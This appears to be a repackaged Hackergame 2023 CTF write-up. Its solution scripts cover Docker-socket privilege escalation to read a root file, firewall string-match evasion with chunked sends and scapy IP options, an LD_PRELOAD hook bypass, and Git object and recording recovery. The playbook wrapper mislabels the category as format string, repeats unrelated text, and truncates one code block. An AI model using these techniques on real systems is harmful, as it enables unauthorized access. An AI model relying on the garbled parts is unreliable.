# Hackergame 2023 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6160602577B62EAD`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/GZTime/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/GZTime/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

~~充值 648 即可获得 flag~~ 请求参数在 url 参数中，可以改成 ?similarity=114514 直接通过，之后就能成功启动 ~yuangame2023~ 了。 题外话，想当年做量子藏宝图的时候还不知道什么是旅行者。 现在已经是一个快要 58 级的旅行者了（划掉 <REDACTED_FLAG>

## Concept

~~充值 648 即可获得 flag~~ 请求参数在 url 参数中，可以改成 ?similarity=114514 直接通过，之后就能成功启动 ~yuangame2023~ 了。 题外话，想当年做量子藏宝图的时候还不知道什么是旅行者。 现在已经是一个快要 58 级的旅行者了（划掉 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Hackergame 2023 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- Git? Git!
- Docker for Everyone
- 惜字如金 2.0

## Tools

python, pwntools, file, wireshark, git, docker, sage

## Phases

### analysis: 组委会模拟器

~~不会有人手动点吧~~ F12 分析流量可以知道，服务器给出了一系列时间戳和信息，算好时间发送 delete 请求，等待结果就好。 <REDACTED_FLAG>

```py
import requests
import re

cookies = {
    'session': '...'
}

s = requests.Session()

r = s.post('http://{target_ip}:10021/api/getMessages', cookies=cookies)

msg = r.json()

to_read = msg['messages']

import time
import tqdm

pattern = re.compile(r'hack\[(.*)\]')
start = time.time()

for idx, m in tqdm.tqdm(enumerate(to_read)):
    nxt = float(m['delay'])
    if pattern.search(m['text']) is not None:

        while time.time() - start < nxt + 0.4:
            time.sleep(1)

        r = s.post('http://{target_ip}:10021/api/deleteMessage',
                   cookies=cookies, json={'id': idx})

        if not r.json()['success']:
            print(r.json())
            break

r = s.post('http://{target_ip}:10021/api/getflag', cookies=cookies)

r.json()
```

### analysis: Git? Git!

Git 的全部数据均压缩后存储在 .git/objects 中，因此可以直接解压缩后搜索 flag。 <REDACTED_FLAG>

```py
import os
import zlib

path = "./ML-Course-Notes/.git/objects"

for (path, dirs, files) in os.walk(path):
    for file in files:
        name = os.path.join(path, file)
        for ignore in ["info", "pack"]:
            if ignore in name:
                continue

        with open(name, "rb") as f:
            try:
                data = zlib.decompress(f.read())
                if b"flag" in data:
                    print("[+]: " + name)
                    s = data.decode()
                    pos = s.find("flag")
                    print(s[pos:pos+50])
            except:
                print("Error: " + name)
                continue
```

### analysis: Docker for Everyone

Docker 是区分前后端的进程，使用 docker 命令是向 socket 发送请求，实际的执行和文件访问权限为 daemon 的所有者，本道题中也就是 root，因此可以通过挂载的方式读取 flag。 <REDACTED_FLAG>

```bash
alpine:~$ docker run -it --rm -v /dev/shm/flag:/flag alpine sh
/ # ls
bin    etc    home   media  opt    root   sbin   sys    usr
dev    flag   lib    mnt    proc   run    srv    tmp    var
/ # cat flag
<REDACTED_FLAG>
```

### analysis: 惜字如金 2.0

比去年要利用 coppersmith 解密的简单多了。 由于五行都只有一个字母缺失，可以尝试手动解题，找到这个很像是答案的解.jpg <REDACTED_FLAG>

```py
codes = [
    'nymeh1niwemflcir}echaet@',
    'a3g7}kidgojernoetlsup?h@',
    'ullw!f5soadrhwnrsnstnoeq', # f 之前补充一个
    'ctt{l-findiehaai{oveatas', # { 之前补充一个
    'tty9kxborszstguyd?!blm-p'  # g 之前补充一个
]

flag_seq = [53, 41, 85, 109, 75, 1, 33, 48, 77, 90,
            17, 118, 36, 25, 13, 89, 90, 3, 63, 25,
            31, 77, 27, 60, 3, 118, 24, 62, 54, 61,
            25, 63, 77, 36, 5, 32, 60, 67, 113, 28]

result = []
cmap = []

for i in flag_seq:
    code = codes[i // 24]
    cmap.append(i // 24)
    result.append(code[i % 24])

print(cmap)
print(str(result).replace("'", ''))

"".join(result)
```

### analysis: 🪐 高频率星球

大概读懂文件内容的情况下，将出现的因为 less 存在控制字符序列全部替换删除，恢复原文件。 程序运行时的 asciinema_restore.rec 已经去除了 less 之前的内容。 <REDACTED_FLAG>

```py
import os
import json

file = "./asciinema_restore.rec"

with open(file, "rb") as f:
    data = f.read()

data = data.split(b"\n")
res = []

syms = [
    b':\x1b[K',
    b'~\x1b[K',
    b'\r\x1b[K \x1b[KESC\x08\x08\x08ESC',
    b'\r\x1b[K',
    b'\x1b[7mflag.js\x1b[27m\x1b[K',
    b'\x1b[K[\x08[',
    b'\x1b[K~\x08~',
    b'\x1b[K6\x086',
    b'\x1b[7m(END)'
    b'\x1b[27m\x1b[K'
]

for line in data:
    try:
        ret = json.loads(line)
        ret = ret[2].encode()

        if b"\r\x1b[K \x1b[KESC\x08\x08" in ret and len(ret) <= 39:
            continue

        for i in syms:
            ret = ret.replace(i, b"")

        res.append(ret)
    except:
        pass

with open("res.js", "wb") as f:
    f.write(b"".join(res))

os.system("node res.js")
```

### analysis: 🪐 流式星球

~~MyGo 下载好了一直没看呜呜呜~~ 在 ipynb 中一步一步尝试求解。首先对于可能的长度进行因式分解： 尝试提取一些后，根据输出对宽度进行增减测试，二分可以快速得到如下常量： 之后提取： 可以在图片中找到 flag 内容。 <REDACTED_FLAG>

```py
import cv2
import numpy as np
from tqdm import tqdm
from itertools import combinations
import itertools
import math
from PIL import Image

length = 0
buffer = None
with open('./video.bin', 'rb') as f:
    buffer = np.fromfile(f, dtype=np.uint8)
    buffer = buffer.reshape(-1, 3)
    length = buffer.shape[0]

def prime_factor(num):
    original_num = num
    factors = []
    for i in range(2, int(math.sqrt(num)) + 1):
        while num % i == 0:
            factors.append(i)
            num //= i

    if num > 1:
        factors.append(num)

    result = np.prod(factors)

    if result != original_num:
        raise Exception('not prime factor: {}'.format(original_num))

    return factors

possible_factors = {}

# try to factorize the length
for i in range(100):
    fs = prime_factor(length + i)

    # must have at least 4 factors
    if len(fs)  3000:
                    continue
                extract(real_len, width)
```

### analysis: 🪐 流式星球 (command 2)

~~MyGo 下载好了一直没看呜呜呜~~ 在 ipynb 中一步一步尝试求解。首先对于可能的长度进行因式分解： 尝试提取一些后，根据输出对宽度进行增减测试，二分可以快速得到如下常量： 之后提取： 可以在图片中找到 flag 内容。 <REDACTED_FLAG>

```py
frame_width = 427
frame_height = 759
file_len = 0
frame_size = frame_width * frame_height
frame_count = length // frame_size

for real_len in possible_factors.keys():
    if real_len % frame_width != 0 or real_len % frame_height != 0:
        continue

    print(real_len)
    file_len = real_len

file_len - length
```

### analysis: 🪐 流式星球 (command 3)

~~MyGo 下载好了一直没看呜呜呜~~ 在 ipynb 中一步一步尝试求解。首先对于可能的长度进行因式分解： 尝试提取一些后，根据输出对宽度进行增减测试，二分可以快速得到如下常量： 之后提取： 可以在图片中找到 flag 内容。 <REDACTED_FLAG>

```py
size = (frame_width, frame_height)

for i in range(frame_count):
    img = buffer[i * frame_size:(i + 1) * frame_size].reshape(
        (frame_height, frame_width, 3))
    cv2.imwrite(f'./img/{i}.png', img)
```

### analysis: 我的 POST

想要抵抗 --algo bm --string "POST" 只需要将一个 HTTP 请求分块发送，使得无法对 POST 进行全文匹配即可。 <REDACTED_FLAG>

```py
http_request = [
    " / HTTP/1.1",
    "Host: {}:{}".format(addr, port),
    "Content-Length: 100",
    "Content-Type: application/x-www-form-urlencoded",
    "",
    token
]

req = "\r\n".join(http_request)

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((addr, int(port)))

s.send(b"PO")
s.send(b"ST")

s.send(req.encode())

print(s.recv(1024).decode())
```

### analysis: 我的 GET

对于如下的规则进行考量： m string --algo bm --from 0 --to 50 --string "GET / HTTP" -j ACCEPT 不止是 TCP 包，全部流量包的前 50bytes 中均需要存在 GET / HTTP 字符串。最开始考虑使用固定值之间的空隙来存放，后续经过本地的抓包计算，空间不足，如果放在 TCP Options 中也可能导致超出 50bytes 的范围。 于是考虑向 IP 层添加信息，~~这道题卡住主要是因为不知道 scapy~~，后续知道了后，很快就成功实现。 又一个坑是操作系统可能会抢答 TCP 包，在它没有维护这个 socket 的时候，会尝试 RST，干扰我们的请求。因此需要使用本地 iptables 进行 drop。 在发送请求包的同时，给 OpenVPN 的虚拟网卡挂上 wireshark，就能获取到回复了。 当遇到流量不符合预期的时候最好的办法是重启 OpenVPN，~~别问我怎么知道的和卡了多久~~。

```bash
sudo iptables -A INPUT -p tcp -s "{target_ip}" --sport 18082 -j DROP
```

### analysis: 我的 GET (command 2)

对于如下的规则进行考量： m string --algo bm --from 0 --to 50 --string "GET / HTTP" -j ACCEPT 不止是 TCP 包，全部流量包的前 50bytes 中均需要存在 GET / HTTP 字符串。最开始考虑使用固定值之间的空隙来存放，后续经过本地的抓包计算，空间不足，如果放在 TCP Options 中也可能导致超出 50bytes 的范围。 于是考虑向 IP 层添加信息，~~这道题卡住主要是因为不知道 scapy~~，后续知道了后，很快就成功实现。 又一个坑是操作系统可能会抢答 TCP 包，在它没有维护这个 socket 的时候，会尝试 RST，干扰我们的请求。因此需要使用本地 iptables 进行 drop。 在发送请求包的同时，给 OpenVPN 的虚拟网卡挂上 wireshark，就能获取到回复了。 当遇到流量不符合预期的时候最好的办法是重启 OpenVPN，~~别问我怎么知道的和卡了多久~~。

```py
from scapy.all import *

token = ""

ip = IP(
    dst="{target_ip}",
    options=bytes([15, 12]) + b"GET / HTTP"
)

sport, dport = 61451, 18082

http_request = [
    "POST / HTTP/1.1",
    "Host: {target_ip}:18082",
    "Content-Length: 100",
    "Content-Type: application/x-www-form-urlencoded",
    "",
    token
]

data = "\r\n".join(http_request).encode()

seq = RandInt()

SYN = TCP(sport=sport, dport=dport, flags='S', seq=seq)

SYNACK = sr1(ip / SYN)
print(f"[+] SYNACK: seq={SYNACK.seq} ack={SYNACK.ack}")

ACK = TCP(sport=sport, dport=dport, flags='A', seq=SYNACK.ack, ack=SYNACK.seq + 1)

send(ip / ACK)
print(f"[+] ACK sent: seq={ACK.seq} ack={ACK.ack}")

DATA = TCP(sport=sport, dport=dport, flags='PA', seq=SYNACK.ack, ack=SYNACK.seq + 1) / data
DATAACK = sr1(ip / DATA)

print(f"[+] DATAACK: seq={DATAACK.seq} ack={DATAACK.ack}")
```

### analysis: LD_PRELOAD, love!

LD_PRELOAD 是 Linux 下的一个环境变量，可以用来指定动态链接库的加载路径，可以用来劫持函数调用。 因此我们只需要正确加载原有的 libc.so.6 中的函数进行使用即可。

```c
static FILE *(*real_real_fopen)(const char *restrict, const char *restrict) = NULL;

int main() {
    void *handle = dlopen("/lib/x86_64-linux-gnu/libc.so.6", RTLD_LAZY);
    real_real_fopen = dlsym(handle, "fopen");

    printf("ptr: %p\n", real_real_fopen);
    printf("pid: %d\n", getpid());

    // open flag and read
    FILE *fp = real_real_fopen("/flag", "r");

    char buf[0x100];
    fread(buf, 1, 0x100, fp);
    printf("%s\n", buf);

    return 0;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/GZTime/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/GZTime/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
